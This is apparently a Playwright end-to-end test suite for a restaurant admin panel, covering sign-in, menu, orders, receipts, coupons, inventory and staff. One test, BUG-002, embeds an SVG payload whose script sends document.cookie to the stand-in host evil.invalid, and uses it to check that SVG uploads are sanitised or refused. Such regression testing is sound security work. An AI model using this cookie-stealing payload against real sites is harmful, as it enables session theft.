import { URLS, expect, sweepNav, test } from '../support/fixtures.js'

const OWNER = '.auth/owner.json'
const go = (page, path) => page.goto(`${URLS.admin}${path}`)
const main = (page) => page.getByRole('main')

/** The admin panel's own confirmation dialog: the primary action is the last button. */
async function confirmAction(page, name) {
    const box = page.getByRole('alertdialog').or(page.getByRole('dialog')).last()
    await expect(box).toBeVisible()
    await (name ? box.getByRole('button', { name }) : box.getByRole('button').last()).click()
}

/** A real PNG drawn by the browser (so the cropper gets a normal photo-sized image). */
async function makePng(page) {
    const b64 = await page.evaluate(() => {
        const c = document.createElement('canvas')
        c.width = 480
        c.height = 300
        const g = c.getContext('2d')
        g.fillStyle = '#d98b2b'
        g.fillRect(0, 0, 480, 300)
        g.fillStyle = '#fff'
        g.fillRect(140, 80, 200, 140)
        return c.toDataURL('image/png').split(',')[1]
    })
    return Buffer.from(b64, 'base64')
}

/** "Upload & crop" in a dialog: pick the file, then accept the crop. */
async function uploadAndCrop(page, dialog, file) {
    const chooser = page.waitForEvent('filechooser')
    await dialog.getByRole('button', { name: 'Upload & crop' }).click()
    await (await chooser).setFiles(file)
    const apply = page.getByRole('button', { name: 'Apply crop' })
    await expect(apply).toBeEnabled()
    await apply.click()
    await expect(apply).toBeHidden()
    await expect(dialog.getByRole('button', { name: 'Change & crop' })).toBeVisible()
}

async function staffLogin(page, phone, pin) {
    await go(page, '/login')
    await page.getByRole('button', { name: 'Staff / Manager (PIN)' }).click()
    await page.getByLabel('Mobile number').fill(phone)
    await page.getByLabel('6-digit PIN').fill(pin)
    await page.getByRole('button', { name: 'Sign in with PIN' }).click()
}

test.describe('Admin: sign-in', () => {
    test('owner: wrong password shows an error', async ({ page, seed }) => {
        await go(page, '/login')
        await page.getByLabel('Email address').fill(seed.main.email)
        await page.getByLabel('Password', { exact: true }).fill('Wrong-password-1')
        await page.getByRole('button', { name: 'Sign in', exact: true }).click()
        await expect(page.getByText(/invalid|incorrect|wrong/i).first()).toBeVisible()
        await expect(page).toHaveURL(/\/login/)
    })

    test('kitchen staff signs in with PIN and only sees permitted pages', async ({ page, seed }) => {
        await staffLogin(page, seed.main.kitchen.phone, seed.staffPin)
        await expect(page).not.toHaveURL(/\/login/)
        const nav = page.getByRole('navigation').first()
        await expect(nav.getByRole('link', { name: 'Orders' })).toBeVisible()
        await expect(nav.getByRole('link', { name: 'Branches & Staff' })).toHaveCount(0)
        await expect(nav.getByRole('link', { name: 'Coupons' })).toHaveCount(0)
        await expect(nav.getByRole('link', { name: 'Settings' })).toHaveCount(0)

        // Typing the URL does not open the staff page either.
        await go(page, '/staff')
        await expect(main(page).getByRole('button', { name: '+ Add Staff' })).toHaveCount(0)
    })

    // BUG-020: the Menu page asks for the branch list (staff.view permission) for every role, so kitchen staff get 403s.
    test('BUG-020: kitchen staff can open every permitted page without failed API calls', async ({ page, seed }) => {
        await staffLogin(page, seed.main.kitchen.phone, seed.staffPin)
        await expect(page).not.toHaveURL(/\/login/)
        const { visited, problems } = await sweepNav(page, URLS.admin)
        expect(visited).toContain('/menu')
        // Expected to fail only while the exact BUG-020 symptom is present; any other problem fails for real,
        // and once the bug is fixed (no problems) the test passes normally.
        const isBug020 = (p) => /^\/menu: (HTTP 403 GET .*\/admin\/staff\/branches$|console: .*status of 403)/.test(p)
        test.fail(problems.length > 0 && problems.every(isBug020), 'BUG-020: Menu page calls GET /admin/staff/branches (403 for kitchen staff)')
        expect(problems).toEqual([])
    })

    test('staff: wrong PIN is refused', async ({ page, seed }) => {
        await staffLogin(page, seed.main.cashier.phone, '000000')
        await expect(page.getByText(/invalid|incorrect|wrong/i).first()).toBeVisible()
        await expect(page).toHaveURL(/\/login/)
    })
})

test.describe('Admin: owner', () => {
    test.use({ storageState: OWNER })

    test('owner: every page in the navigation loads without errors or failed API calls', async ({ page }) => {
        test.setTimeout(90_000)
        const { visited, problems } = await sweepNav(page, URLS.admin)
        expect(visited).toEqual(expect.arrayContaining(['/', '/orders', '/menu', '/tables', '/staff', '/coupons', '/reports', '/settings']))
        expect(problems).toEqual([])
    })

    test('dashboard and navigation', async ({ page, consoleErrors }) => {
        await go(page, '/')
        await expect(page.getByRole('heading', { name: 'Restaurant Dashboard', level: 1 })).toBeVisible()
        await expect(main(page)).toContainText('2 dishes · 2 staff')
        await page.getByRole('navigation').first().getByRole('link', { name: 'Menu', exact: true }).click()
        await expect(page.getByRole('heading', { name: 'Menu', level: 1 })).toBeVisible()
        expect(consoleErrors.filter((e) => !/favicon|DevTools/i.test(e))).toEqual([])
    })

    test('menu: create a category and a dish, toggle stock, delete the dish', async ({ page }) => {
        await go(page, '/menu')
        await page.getByRole('button', { name: '+ Category' }).click()
        const cat = page.getByRole('dialog', { name: 'New food category' })
        await cat.getByLabel('Category name').fill('Desserts')
        await cat.getByRole('button', { name: 'Create category' }).click()
        await expect(cat).toBeHidden()
        await expect(main(page).getByRole('button', { name: /^Desserts/ })).toBeVisible()

        await page.getByRole('button', { name: '+ Add Dish' }).click()
        const dish = page.getByRole('dialog', { name: 'Create menu item' })
        await dish.getByPlaceholder('e.g. Margherita Pizza, Veg Chowmein, Family Combo').fill('Gulab Jamun')
        await dish.getByRole('combobox').first().selectOption({ label: 'Desserts' })
        await dish.getByPlaceholder('100').fill('80')
        await dish.getByRole('button', { name: 'Add to menu' }).click()
        await expect(dish).toBeHidden()

        // innermost element holding both the dish heading and its buttons = the dish card
        const card = main(page).locator('div')
            .filter({ has: page.getByRole('heading', { name: 'Gulab Jamun', level: 3 }) })
            .filter({ has: page.getByRole('button', { name: 'Delete', exact: true }) }).last()
        await expect(card).toContainText('₹80')
        await card.getByRole('button', { name: 'In stock' }).click()
        await expect(card.getByRole('button', { name: 'Unavailable' })).toBeVisible()
        await card.getByRole('button', { name: 'Delete' }).click()
        await confirmAction(page)
        await expect(page.getByRole('heading', { name: 'Gulab Jamun', level: 3 })).toHaveCount(0)
    })

    test('menu: upload & crop a dish photo; it is stored and served as a raster image', async ({ page }) => {
        await go(page, '/menu')
        await page.getByRole('button', { name: '+ Add Dish' }).click()
        const dish = page.getByRole('dialog', { name: 'Create menu item' })
        await dish.getByPlaceholder('e.g. Margherita Pizza, Veg Chowmein, Family Combo').fill('Masala Chai')
        await dish.getByPlaceholder('100').fill('30')
        await uploadAndCrop(page, dish, { name: 'chai.png', mimeType: 'image/png', buffer: await makePng(page) })
        await dish.getByRole('button', { name: 'Add to menu' }).click()
        await expect(dish).toBeHidden()

        const photo = main(page).getByRole('img', { name: 'Masala Chai' })
        await expect(photo).toBeVisible()
        const src = await photo.getAttribute('src')
        expect(src).toMatch(/\/uploads\/admin\/[0-9a-f]{24}\/menu\/dish-[^/]+\.(png|webp|jpe?g)$/)
        const file = await page.request.get(src)
        expect(file.status()).toBe(200)
        expect(file.headers()['content-type']).toMatch(/^image\/(png|webp|jpeg)/)
    })

    test('BUG-002: an SVG dish photo never reaches storage as SVG', async ({ page, seed }) => {
        const SVG = '<svg xmlns="http://www.w3.org/2000/svg" width="400" height="250"><rect width="400" height="250" fill="#c33"/>' +
            '<script>fetch("https://evil.invalid/?c="+document.cookie)</script></svg>'

        // Through the UI: the cropper redraws the picture, so what is uploaded is a PNG, not the SVG (scripts dropped).
        await go(page, '/menu')
        await page.getByRole('button', { name: '+ Add Dish' }).click()
        const dish = page.getByRole('dialog', { name: 'Create menu item' })
        await dish.getByPlaceholder('e.g. Margherita Pizza, Veg Chowmein, Family Combo').fill('Svg Samosa')
        await dish.getByPlaceholder('100').fill('25')
        await uploadAndCrop(page, dish, { name: 'samosa.svg', mimeType: 'image/svg+xml', buffer: Buffer.from(SVG) })
        await dish.getByRole('button', { name: 'Add to menu' }).click()
        await expect(dish).toBeHidden()
        const src = await main(page).getByRole('img', { name: 'Svg Samosa' }).getAttribute('src')
        expect(src).not.toMatch(/\.svg$/i)
        const stored = await page.request.get(src)
        expect(stored.headers()['content-type']).toMatch(/^image\/(png|webp)/)
        expect((await stored.body()).toString('latin1')).not.toContain('<script')

        // Straight to the API (no cropper): the server refuses the SVG, and the dish keeps its old photo.
        const item = `${URLS.api}/admin/menu/items/${seed.main.items.naan.id}`
        const res = await page.request.patch(item, {
            data: { imageUrl: `data:image/svg+xml;base64,${Buffer.from(SVG).toString('base64')}` },
        })
        expect(res.status()).toBe(400)
        expect((await res.json()).message).toBe('Unsupported image type "image/svg+xml".')
        await go(page, '/menu')
        await expect(main(page).getByRole('img', { name: 'Butter Naan' })).toHaveCount(0)
    })

    test('take order (POS) for a table, then move it through the kitchen flow', async ({ page }) => {
        await go(page, '/take-order')
        await page.getByRole('button', { name: /^Table T1/ }).click()
        await expect(main(page)).toContainText('Taking order for Table T1.')
        await main(page).locator('div')
            .filter({ has: page.getByText('Paneer Tikka', { exact: true }) })
            .filter({ has: page.getByRole('button', { name: '+ Add' }) }).last()
            .getByRole('button', { name: '+ Add' }).click()
        await page.getByPlaceholder('Customer name (optional)').fill('Walk-in Ravi')
        await page.getByRole('button', { name: 'Place Order' }).click()
        await expect(page.getByRole('button', { name: 'Place Order' })).toBeHidden()

        await go(page, '/orders')
        const order = main(page).locator('div')
            .filter({ hasText: 'Walk-in Ravi' })
            .filter({ has: page.getByRole('button', { name: /^(Start Preparing|Mark Ready|Mark Served|Complete & Close)$/ }) }).last()
        await expect(order).toContainText('Paneer Tikka')
        for (const [action, label] of [['Start Preparing', 'Mark Ready'], ['Mark Ready', 'Mark Served'], ['Mark Served', 'Complete & Close']]) {
            await order.getByRole('button', { name: action }).click()
            await expect(order.getByRole('button', { name: label })).toBeVisible()
        }
    })

    test('thermal receipt: print the restaurant name, the branch name or both', async ({ page, seed }) => {
        // Runs after the POS flow above, which leaves this order ready to complete.
        await page.addInitScript(() => {
            window.__printed = []
            window.open = () => ({
                document: { write: (html) => window.__printed.push(html), close() {} },
                focus() {}, print() {}, close() {},
            })
        })
        const openReceipt = async () => {
            await go(page, '/orders')
            await main(page).getByRole('button', { name: /^Completed/ }).click() // the default tab hides closed orders
            await page.getByRole('button', { name: /^Thermal Receipt/ }).first().click()
            return page.getByRole('dialog')
        }
        const printed = async (dialog) => {
            await dialog.getByRole('button', { name: 'Print Thermal Receipt' }).click()
            return page.evaluate(() => window.__printed.at(-1))
        }
        const { restaurantName } = seed.main

        await go(page, '/orders')
        await main(page).getByRole('button', { name: 'Complete & Close' }).first().click()
        await expect(main(page).getByRole('button', { name: 'Complete & Close' })).toHaveCount(0)

        let dialog = await openReceipt()
        await expect(dialog.getByRole('radio', { name: 'Both' })).toBeChecked()
        let html = await printed(dialog)
        expect(html).toContain(restaurantName)
        expect(html).toContain('Main Branch')

        await dialog.getByRole('radio', { name: 'Restaurant' }).click()
        html = await printed(dialog)
        expect(html).toContain(restaurantName)
        expect(html).not.toContain('Main Branch')

        await go(page, '/settings')
        await page.getByRole('radio', { name: 'Branch name' }).click()
        await page.getByRole('button', { name: 'Save changes' }).click()
        await expect(main(page)).toContainText('Settings saved')

        dialog = await openReceipt()
        await expect(dialog.getByRole('radio', { name: 'Branch' })).toBeChecked()
        html = await printed(dialog)
        expect(html).toContain('Main Branch')
        expect(html).not.toContain(restaurantName)
        await page.screenshot({ path: 'test-results/receipt.png' })
    })

    test('coupons: create, pause and delete', async ({ page }) => {
        await go(page, '/coupons')
        await page.getByRole('button', { name: '+ Create Coupon' }).click()
        const dialog = page.getByRole('dialog').last()
        await dialog.getByPlaceholder('e.g. WELCOME20').fill('DIWALI25')
        await dialog.getByPlaceholder('e.g. Weekend 20% Off').fill('Diwali 25% off')
        await dialog.locator('input[type="number"]').first().fill('25')
        await dialog.getByRole('button', { name: 'Create Coupon' }).click()
        await expect(main(page)).toContainText('DIWALI25')

        const card = main(page).locator('div')
            .filter({ has: page.getByText('DIWALI25', { exact: true }) })
            .filter({ has: page.getByRole('button', { name: /^(Pause|Activate)$/ }) }).last()
        await card.getByRole('button', { name: 'Pause' }).click()
        await expect(card.getByRole('button', { name: 'Activate' })).toBeVisible()
        await card.getByRole('button', { name: 'Delete' }).click()
        await confirmAction(page)
        await expect(main(page)).not.toContainText('DIWALI25')
    })

    test('inventory: add stock to an item', async ({ page }) => {
        await go(page, '/inventory')
        await expect(main(page)).toContainText('20kg')
        await main(page).getByRole('button', { name: 'Add', exact: true }).first().click()
        const dialog = page.getByRole('dialog').last()
        await dialog.getByRole('spinbutton', { name: 'How much did you buy?' }).fill('5')
        await dialog.getByLabel('Note (optional)').fill('Morning delivery')
        await dialog.getByRole('button', { name: 'Add to stock' }).click()
        await expect(dialog).toBeHidden()
        await expect(main(page)).toContainText('25kg')
    })

    test('staff: add a waiter; the generated PIN is shown once and works', async ({ page, browser }) => {
        await go(page, '/staff')
        await page.getByRole('button', { name: '+ Add Staff' }).click()
        const dialog = page.getByRole('dialog', { name: 'Add Staff to Main Branch' })
        await dialog.getByPlaceholder('e.g. Amit Verma').fill('Wasim Waiter')
        await dialog.getByPlaceholder('+91 98765 00000').fill('9811100055')
        await dialog.getByRole('button', { name: 'Add staff member' }).click()

        const pinBox = page.getByRole('dialog', { name: 'Login PIN for Wasim Waiter' })
        await expect(pinBox).toBeVisible()
        const pin = (await pinBox.getByLabel(/^PIN /).innerText()).trim()
        expect(pin).toMatch(/^\d{6}$/)
        await pinBox.getByRole('button', { name: "I've noted the PIN" }).click()
        await expect(pinBox).toBeHidden()
        await expect(main(page).getByRole('heading', { name: 'Wasim Waiter', level: 3 })).toBeVisible()

        // Empty storage: browser.newContext() would otherwise inherit the owner session from test.use.
        const ctx = await browser.newContext({ storageState: { cookies: [], origins: [] } })
        const staffPage = await ctx.newPage()
        await staffLogin(staffPage, '9811100055', pin)
        await expect(staffPage).not.toHaveURL(/\/login/)
        await ctx.close()
    })

    test('reports and settings pages load', async ({ page }) => {
        await go(page, '/reports')
        await expect(page.getByRole('button', { name: 'Export CSV' })).toBeVisible()
        await go(page, '/settings')
        await expect(page.getByRole('heading', { level: 1 })).toBeVisible()
    })

    test('support: send a message to the super admin', async ({ page }) => {
        await go(page, '/support')
        await page.getByPlaceholder('Type your message to Super Admin…').fill('How do I add a second branch?')
        await page.getByRole('button', { name: 'Send' }).click()
        await expect(main(page)).toContainText('How do I add a second branch?')
    })

    test('logout returns to the login page', async ({ browser }) => {
        // Separate context, so the saved owner session used by the other tests stays valid.
        const ctx = await browser.newContext({ storageState: OWNER })
        const page = await ctx.newPage()
        await go(page, '/')
        await page.getByRole('button', { name: /log ?out|sign ?out/i }).or(page.getByRole('button', { name: /profile|account|menu/i })).first().click()
        const logout = page.getByRole('button', { name: /log ?out|sign ?out/i }).or(page.getByRole('menuitem', { name: /log ?out|sign ?out/i }))
        if (await logout.first().isVisible()) await logout.first().click()
        await expect(page).toHaveURL(/\/login/)
        await ctx.close()
    })
})
